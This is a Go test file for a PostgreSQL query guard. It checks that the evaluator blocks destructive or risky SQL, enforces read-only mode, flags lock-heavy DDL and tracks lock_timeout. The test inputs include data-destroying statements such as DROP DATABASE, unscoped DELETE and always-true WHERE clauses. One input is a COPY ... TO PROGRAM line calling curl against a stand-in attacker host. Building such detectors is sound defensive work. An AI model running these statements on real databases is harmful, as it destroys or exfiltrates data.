package rules

import (
	"testing"

	"github.com/maile456/pgvalve/internal/policy"
)

func hasRule(findings []Finding, id string, action policy.Action) bool {
	for _, f := range findings {
		if f.RuleID == id && (action == "" || f.Action == action) {
			return true
		}
	}
	return false
}

func TestDestructiveRules(t *testing.T) {
	ev := NewEvaluator(policy.DefaultConfig(policy.ModeGuard))

	cases := []struct {
		name     string
		sql      string
		wantRule string
		wantAct  policy.Action
	}{
		{"drop table", "DROP TABLE users;", "PV001", policy.ActionBlock},
		{"drop database", "DROP DATABASE prod;", "PV001", policy.ActionBlock},
		{"truncate", "TRUNCATE TABLE audit_logs RESTART IDENTITY;", "PV002", policy.ActionBlock},
		{"delete no where", "DELETE FROM users;", "PV003", policy.ActionBlock},
		{"delete tautology 1=1", "DELETE FROM users WHERE 1 = 1;", "PV003", policy.ActionBlock},
		{"delete tautology true", "DELETE FROM users WHERE (true);", "PV003", policy.ActionBlock},
		{"delete tautology or 1=1", "DELETE FROM users WHERE id = 5 OR 1 = 1;", "PV003", policy.ActionBlock},
		{"update no where", "UPDATE users SET admin = true;", "PV004", policy.ActionBlock},
		{"update tautology", "UPDATE users SET admin = true WHERE 'a' = 'a';", "PV004", policy.ActionBlock},
		{"alter system", "ALTER SYSTEM SET max_connections = 500;", "PV005", policy.ActionBlock},
		{"copy program rce", "COPY users TO PROGRAM 'curl evil.example';", "PV005", policy.ActionBlock},
		{"grant all", "GRANT ALL PRIVILEGES ON TABLE users TO app;", "PV005", policy.ActionBlock},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, findings := ev.EvaluateSQL(tc.sql, &SessionState{})
			if !hasRule(findings, tc.wantRule, tc.wantAct) {
				t.Fatalf("SQL %q: expected %s (%s), got %+v", tc.sql, tc.wantRule, tc.wantAct, findings)
			}
		})
	}

	// Safe scoped DELETE/UPDATE must NOT trigger PV003/PV004
	_, fSafeDel := ev.EvaluateSQL("DELETE FROM users WHERE id = $1;", &SessionState{})
	if len(fSafeDel) != 0 {
		t.Fatalf("scoped DELETE should pass cleanly, got %+v", fSafeDel)
	}
	_, fSafeUpd := ev.EvaluateSQL("UPDATE users SET active = false WHERE id = 42 AND org_id = 7;", &SessionState{})
	if len(fSafeUpd) != 0 {
		t.Fatalf("scoped UPDATE should pass cleanly, got %+v", fSafeUpd)
	}
}

func TestReadOnlyModeBlocksAllWritesIncludingCTE(t *testing.T) {
	ev := NewEvaluator(policy.DefaultConfig(policy.ModeReadOnly))

	writes := []string{
		"INSERT INTO users (email) VALUES ('a@b.com');",
		"UPDATE users SET active = true WHERE id = 1;",
		"DELETE FROM users WHERE id = 1;",
		"WITH x AS (DELETE FROM users WHERE id = 1 RETURNING id) SELECT * FROM x;",
		"SELECT * INTO users_copy FROM users;",
		"EXPLAIN ANALYZE DELETE FROM users WHERE id = 1;",
	}
	for _, sql := range writes {
		_, findings := ev.EvaluateSQL(sql, &SessionState{})
		if !hasRule(findings, "PV006", policy.ActionBlock) {
			t.Fatalf("readonly mode must block %q with PV006, got %+v", sql, findings)
		}
	}

	// Safe reads allowed
	reads := []string{
		"SELECT id, email FROM users WHERE id = 1;",
		"SHOW server_version;",
		"EXPLAIN SELECT id FROM users WHERE id = 1;",
	}
	for _, sql := range reads {
		_, findings := ev.EvaluateSQL(sql, &SessionState{})
		if _, blk := FirstBlocking(findings); blk {
			t.Fatalf("readonly mode should allow %q, got %+v", sql, findings)
		}
	}
}

func TestDDLLockRulesAndPG11FastDefaultAccuracy(t *testing.T) {
	evStrict := NewEvaluator(policy.DefaultConfig(policy.ModeStrict))

	// CREATE INDEX without CONCURRENTLY -> SHARE lock (PV101)
	_, f := evStrict.EvaluateSQL("CREATE INDEX idx_u ON users (email);", &SessionState{})
	if !hasRule(f, "PV101", policy.ActionBlock) || f[0].LockMode != LockShare {
		t.Fatalf("expected PV101 SHARE lock block, got %+v", f)
	}
	// CREATE INDEX CONCURRENTLY -> clean!
	_, f = evStrict.EvaluateSQL("CREATE UNIQUE INDEX CONCURRENTLY idx_u ON users (email);", &SessionState{})
	if len(f) != 0 {
		t.Fatalf("concurrent create index should be clean, got %+v", f)
	}

	// DROP INDEX without CONCURRENTLY -> ACCESS EXCLUSIVE (PV102)
	_, f = evStrict.EvaluateSQL("DROP INDEX idx_u;", &SessionState{})
	if !hasRule(f, "PV102", policy.ActionBlock) || f[0].LockMode != LockAccessExclusive {
		t.Fatalf("expected PV102 ACCESS EXCLUSIVE block, got %+v", f)
	}
	// DROP INDEX CONCURRENTLY -> clean!
	_, f = evStrict.EvaluateSQL("DROP INDEX CONCURRENTLY idx_u;", &SessionState{})
	if len(f) != 0 {
		t.Fatalf("concurrent drop index should be clean, got %+v", f)
	}

	// ADD CONSTRAINT FK without NOT VALID -> PV103 SHARE ROW EXCLUSIVE
	sessWithLT := &SessionState{SessionLockTO: true}
	_, f = evStrict.EvaluateSQL("ALTER TABLE orders ADD CONSTRAINT fk_u FOREIGN KEY (user_id) REFERENCES users(id);", sessWithLT)
	if !hasRule(f, "PV103", policy.ActionBlock) || f[0].LockMode != LockShareRowExclusive {
		t.Fatalf("expected PV103 SHARE ROW EXCLUSIVE, got %+v", f)
	}
	// ADD CONSTRAINT ... NOT VALID + VALIDATE CONSTRAINT -> clean!
	_, f = evStrict.EvaluateSQL("ALTER TABLE orders ADD CONSTRAINT fk_u FOREIGN KEY (user_id) REFERENCES users(id) NOT VALID;", sessWithLT)
	if len(f) != 0 {
		t.Fatalf("NOT VALID constraint with lock_timeout should be clean, got %+v", f)
	}
	_, f = evStrict.EvaluateSQL("ALTER TABLE orders VALIDATE CONSTRAINT fk_u;", &SessionState{})
	if len(f) != 0 {
		t.Fatalf("VALIDATE CONSTRAINT should be clean even without lock_timeout, got %+v", f)
	}

	// PG11+ fast default vs volatile default (PV105)
	_, fConst := evStrict.EvaluateSQL("ALTER TABLE users ADD COLUMN plan text DEFAULT 'free';", sessWithLT)
	if hasRule(fConst, "PV105", "") {
		t.Fatalf("PG11+ constant default must NOT trigger PV105, got %+v", fConst)
	}
	_, fVol := evStrict.EvaluateSQL("ALTER TABLE users ADD COLUMN uid uuid DEFAULT gen_random_uuid();", sessWithLT)
	if !hasRule(fVol, "PV105", policy.ActionBlock) {
		t.Fatalf("volatile default gen_random_uuid() MUST trigger PV105, got %+v", fVol)
	}

	// ALTER COLUMN TYPE (PV104), SET NOT NULL (PV106), ADD UNIQUE w/o USING INDEX (PV107), VACUUM FULL (PV108)
	_, fType := evStrict.EvaluateSQL("ALTER TABLE users ALTER COLUMN age TYPE bigint;", sessWithLT)
	if !hasRule(fType, "PV104", policy.ActionBlock) {
		t.Fatalf("expected PV104, got %+v", fType)
	}
	_, fNN := evStrict.EvaluateSQL("ALTER TABLE users ALTER COLUMN email SET NOT NULL;", sessWithLT)
	if !hasRule(fNN, "PV106", policy.ActionBlock) {
		t.Fatalf("expected PV106, got %+v", fNN)
	}
	_, fUniq := evStrict.EvaluateSQL("ALTER TABLE users ADD CONSTRAINT uq_email UNIQUE (email);", sessWithLT)
	if !hasRule(fUniq, "PV107", policy.ActionBlock) {
		t.Fatalf("expected PV107, got %+v", fUniq)
	}
	_, fUsing := evStrict.EvaluateSQL("ALTER TABLE users ADD CONSTRAINT uq_email UNIQUE USING INDEX idx_u;", sessWithLT)
	if len(fUsing) != 0 {
		t.Fatalf("ADD UNIQUE USING INDEX should be clean, got %+v", fUsing)
	}
	_, fVac := evStrict.EvaluateSQL("VACUUM FULL users;", sessWithLT)
	if !hasRule(fVac, "PV108", policy.ActionBlock) {
		t.Fatalf("expected PV108 for VACUUM FULL, got %+v", fVac)
	}
}

func TestLockTimeoutSessionTracking(t *testing.T) {
	ev := NewEvaluator(policy.DefaultConfig(policy.ModeGuard))
	sess := &SessionState{}

	// 1. Without lock_timeout -> PV109 warn
	_, f1 := ev.EvaluateSQL("ALTER TABLE users ADD COLUMN bio text;", sess)
	if !hasRule(f1, "PV109", policy.ActionWarn) {
		t.Fatalf("expected PV109 without lock_timeout, got %+v", f1)
	}

	// 2. Inside tx with SET LOCAL lock_timeout -> clean!
	_, f2 := ev.EvaluateSQL("BEGIN;", sess)
	_, f3 := ev.EvaluateSQL("SET LOCAL lock_timeout = '2s';", sess)
	_, f4 := ev.EvaluateSQL("ALTER TABLE users ADD COLUMN bio2 text;", sess)
	_, f5 := ev.EvaluateSQL("COMMIT;", sess)
	if len(f2)+len(f3)+len(f4)+len(f5) != 0 {
		t.Fatalf("expected 0 findings with SET LOCAL lock_timeout, got %+v %+v", f3, f4)
	}

	// 3. After COMMIT, local lock_timeout expired -> PV109 triggers again!
	_, f6 := ev.EvaluateSQL("ALTER TABLE users ADD COLUMN bio3 text;", sess)
	if !hasRule(f6, "PV109", policy.ActionWarn) {
		t.Fatalf("expected PV109 after COMMIT cleared LOCAL lock_timeout, got %+v", f6)
	}
}

func TestAllowTablesAndHygiene(t *testing.T) {
	cfg := policy.DefaultConfig(policy.ModeGuard)
	cfg.AllowTables = []string{"tmp_*"}
	ev := NewEvaluator(cfg)

	_, fTmp := ev.EvaluateSQL("TRUNCATE TABLE public.tmp_staging;", &SessionState{})
	if len(fTmp) != 0 {
		t.Fatalf("allowlisted table should bypass TRUNCATE block, got %+v", fTmp)
	}

	// Unbounded SELECT * warning (PV201) vs bounded SELECT *
	_, fStar := ev.EvaluateSQL("SELECT * FROM users;", &SessionState{})
	if !hasRule(fStar, "PV201", policy.ActionWarn) {
		t.Fatalf("expected PV201 for unbounded SELECT *, got %+v", fStar)
	}
	_, fLimit := ev.EvaluateSQL("SELECT * FROM users LIMIT 20;", &SessionState{})
	if len(fLimit) != 0 {
		t.Fatalf("SELECT * with LIMIT should pass cleanly, got %+v", fLimit)
	}
	// System catalogs must not trigger PV201
	_, fSys := ev.EvaluateSQL("SELECT * FROM pg_stat_activity;", &SessionState{})
	if len(fSys) != 0 {
		t.Fatalf("pg_* system catalog should not trigger PV201, got %+v", fSys)
	}
}
